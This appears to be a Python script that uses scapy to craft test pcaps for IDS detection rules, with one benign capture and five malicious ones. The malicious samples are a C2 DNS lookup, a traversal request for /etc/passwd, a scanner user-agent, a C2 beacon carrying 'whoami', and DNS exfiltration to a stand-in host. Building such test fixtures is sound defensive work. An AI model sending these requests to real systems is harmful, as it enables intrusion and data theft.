#!/usr/bin/env python3
"""Craft deterministic malicious and benign pcaps for the snare detection proof.

Each malicious pcap carries exactly one attack that a snare rule must catch;
the benign pcap carries only normal traffic that must raise no alert. Packets
are single-shot (DNS over UDP, or one TCP PSH with the payload) so detection is
deterministic and needs no capture hardware.
"""
from scapy.all import Ether, IP, TCP, UDP, DNS, DNSQR, Raw, wrpcap

CLIENT, SERVER, RESOLVER = "10.0.0.5", "93.184.216.34", "10.0.0.53"


def dns(domain):
    return (Ether() / IP(src=CLIENT, dst=RESOLVER) / UDP(sport=40000, dport=53) /
            DNS(rd=1, qd=DNSQR(qname=domain)))


def tcp_payload(payload, dport=80):
    # one PSH/ACK carrying an application payload; raw-content rules match it
    return (Ether() / IP(src=CLIENT, dst=SERVER) /
            TCP(sport=51000, dport=dport, flags="PA", seq=1, ack=1) / Raw(load=payload))


def http_get(path, host="example.com", ua="Mozilla/5.0"):
    req = (f"GET {path} HTTP/1.1\r\nHost: {host}\r\n"
           f"User-Agent: {ua}\r\nAccept: */*\r\n\r\n")
    return tcp_payload(req.encode())


# --- malicious: one file per technique, named <sid>_<slug>.pcap ---
wrpcap("pcaps/9000001_dns_c2.pcap",        [dns("c2.evil-example.net")])
wrpcap("pcaps/9000002_lfi_traversal.pcap", [http_get("/download?f=../../../../etc/passwd")])
wrpcap("pcaps/9000003_scanner_ua.pcap",    [http_get("/", ua="Nikto/2.1.5")])
wrpcap("pcaps/9000004_c2_marker.pcap",     [tcp_payload(b"POST /gate.php\r\n\r\nid=BEACONv2;cmd=whoami", 8443)])
wrpcap("pcaps/9000005_dns_exfil.pcap",     [dns("ZXhmaWx0cmF0ZWRkYXRhMDE.exfil-example.xyz")])

# --- benign: ordinary traffic, no alert expected ---
wrpcap("pcaps/benign.pcap", [
    dns("www.wikipedia.org"),
    http_get("/articles/networking", host="example.com"),
    tcp_payload(b"POST /api/login\r\n\r\nuser=alice&ok=1", 443),
])
print("pcaps written")
